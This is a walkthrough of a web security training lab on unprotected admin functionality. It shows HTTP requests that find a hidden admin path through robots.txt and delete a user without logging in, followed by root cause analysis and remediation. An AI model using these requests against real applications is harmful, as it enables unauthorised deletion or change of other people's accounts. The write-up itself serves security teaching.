# Unprotected Admin Functionality — Unauthenticated Administrative Access

**Difficulty:** Apprentice  
**Category:** Broken Access Control  
**Vulnerability Type:** Unprotected Admin Functionality / Missing Access Control  
**Impact:** Unauthorized access to administrative functionality and user deletion.

## 1. Vulnerability Overview

Unprotected Admin Functionality occurs when an application exposes administrative endpoints without properly enforcing access controls.

An administrative endpoint should verify that the requester is authenticated and authorized to perform administrative operations. However, if the application allows an unauthenticated visitor to access an admin panel and execute administrative actions, this results in unauthorized access to privileged functionality.

In this lab, the application exposed its administrative panel through a path disclosed in `robots.txt`. I accessed the endpoint directly without logging in to any user account. The panel displayed the user list and provided functionality to delete users.

I successfully deleted the user `carlos`, solving the lab.

## 2. Attack Surface Discovery

### Step 1: Inspecting robots.txt

I started by requesting the application's `robots.txt` file.

**Request:**

```http
GET /robots.txt HTTP/1.1
Host: <LAB-HOST>
```

**Response:**

```text
User-agent: *
Disallow: /administrator-panel
```

The response disclosed the `/administrator-panel` path.

**Why this matters:**

The `robots.txt` file provides instructions to search engine crawlers about which paths should or should not be crawled. It does not enforce access restrictions.

Developers sometimes include sensitive or administrative paths in this file, unintentionally revealing endpoints that an attacker can investigate.

The discovered path was therefore worth testing directly.

## 3. Administrative Panel Access

### Step 2: Accessing the Discovered Endpoint

I directly requested the discovered administrative endpoint without logging in to any user account.

**Request:**

```http
GET /administrator-panel HTTP/1.1
Host: <LAB-HOST>
```

**Response:**

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
```

The response contained the administrative user-management interface.

Relevant HTML:

```html
<h1>Users</h1>

<div>
    <span>wiener - </span>
    <a href="/administrator-panel/delete?username=wiener">Delete</a>
</div>

<div>
    <span>carlos - </span>
    <a href="/administrator-panel/delete?username=carlos">Delete</a>
</div>
```

The panel exposed the application’s user list and provided deletion functionality.

**Important observation:**

I did not authenticate as `wiener` or any other user. I accessed the administrative endpoint directly as an unauthenticated visitor.

Despite the absence of an authenticated user account, the application returned the administrative interface with HTTP `200 OK`.

This demonstrated that the administrative functionality was not properly protected by an authentication or authorization check.

## 4. Vulnerability Exploitation

### Step 3: Identifying the Administrative Action

While inspecting the HTML response, I found the deletion endpoint:

```http
/administrator-panel/delete?username=carlos
```

This revealed how the application handled user deletion:

- Endpoint: `/administrator-panel/delete`
- Parameter: `username`
- Target: `carlos`
- HTTP method: `GET`

The endpoint accepted a username parameter to identify which account should be deleted.

### Step 4: Deleting the Target User

I directly requested the deletion endpoint.

**Request:**

```http
GET /administrator-panel/delete?username=carlos HTTP/1.1
Host: <LAB-HOST>
```

**Response:**

```http
HTTP/1.1 302 Found
Location: /administrator-panel
```

The application returned an HTTP `302 Found` response, redirecting the browser back to the administrative panel.

The redirect itself was not proof of successful deletion. Therefore, I followed the redirect and inspected the updated response.

## 5. Verification

### Step 5: Confirming Successful Deletion

After following the redirect, I received the updated administrative panel.

The response contained:

```html
<p>User deleted successfully!</p>

<h1>Users</h1>

<div>
    <span>wiener - </span>
    <a href="/administrator-panel/delete?username=wiener">Delete</a>
</div>
```

The `carlos` account was no longer present in the user list.

The lab status also changed to:

```text
Congratulations, you solved the lab!
```

This confirmed that the deletion operation had succeeded.

## 6. Root Cause Analysis

The root cause was the absence of proper access-control enforcement on administrative endpoints.

The application failed to verify whether the requester was authorized to access the administrative panel and execute administrative operations.

The following protections were missing:

- **Authentication enforcement:** The administrative interface was accessible without logging in to a user account.
- **Authorization enforcement:** The application did not restrict administrative functionality to users with an appropriate administrative role.
- **Administrative action protection:** The deletion endpoint did not enforce an appropriate privilege check before executing the operation.

As a result, an unauthenticated visitor could access administrative functionality and delete another user's account.

## 7. Impact

In a real-world application, exposing administrative functionality without access controls could allow an attacker to perform unauthorized administrative operations.

Depending on the functionality exposed, potential impacts include:

- Unauthorized deletion of user accounts.
- Unauthorized modification of user information.
- Manipulation of application settings.
- Unauthorized access to administrative data.
- Destruction or disruption of application resources.
- Further compromise through other exposed administrative operations.

The actual impact depends on which administrative functions are accessible through the exposed endpoint.

## 8. Remediation

1. **Enforce authentication:** Require users to authenticate before accessing administrative functionality.

2. **Implement server-side authorization:** Verify the authenticated user's administrative role on every administrative request.

3. **Protect individual administrative endpoints:** Do not assume that protecting the admin panel's main page automatically protects its associated actions.

4. **Use appropriate HTTP methods:** State-changing operations, such as deleting users, should use POST or DELETE instead of GET.

5. **Do not rely on obscurity:** Hiding administrative paths or excluding them through `robots.txt` does not provide security.

6. **Apply least privilege:** Only users with explicitly granted administrative permissions should be able to execute administrative operations.

## 9. Key Learning Points

- `robots.txt` can unintentionally disclose hidden application endpoints.
- A hidden endpoint is not necessarily a protected endpoint.
- Directly requesting discovered paths is an important part of access-control testing.
- Authentication and authorization are separate security controls.
- An application must enforce access controls on every administrative endpoint, not just the administrative interface.
- A successful redirect does not independently confirm that an operation succeeded; inspect the resulting application state.
- Administrative functionality must never be exposed to unauthenticated or unauthorized users.

**Final Takeaway:**

Never assume that an administrative endpoint is protected simply because it is hidden from normal application navigation. Discovering and directly testing hidden endpoints can reveal administrative functionality that is accessible without authentication or authorization.
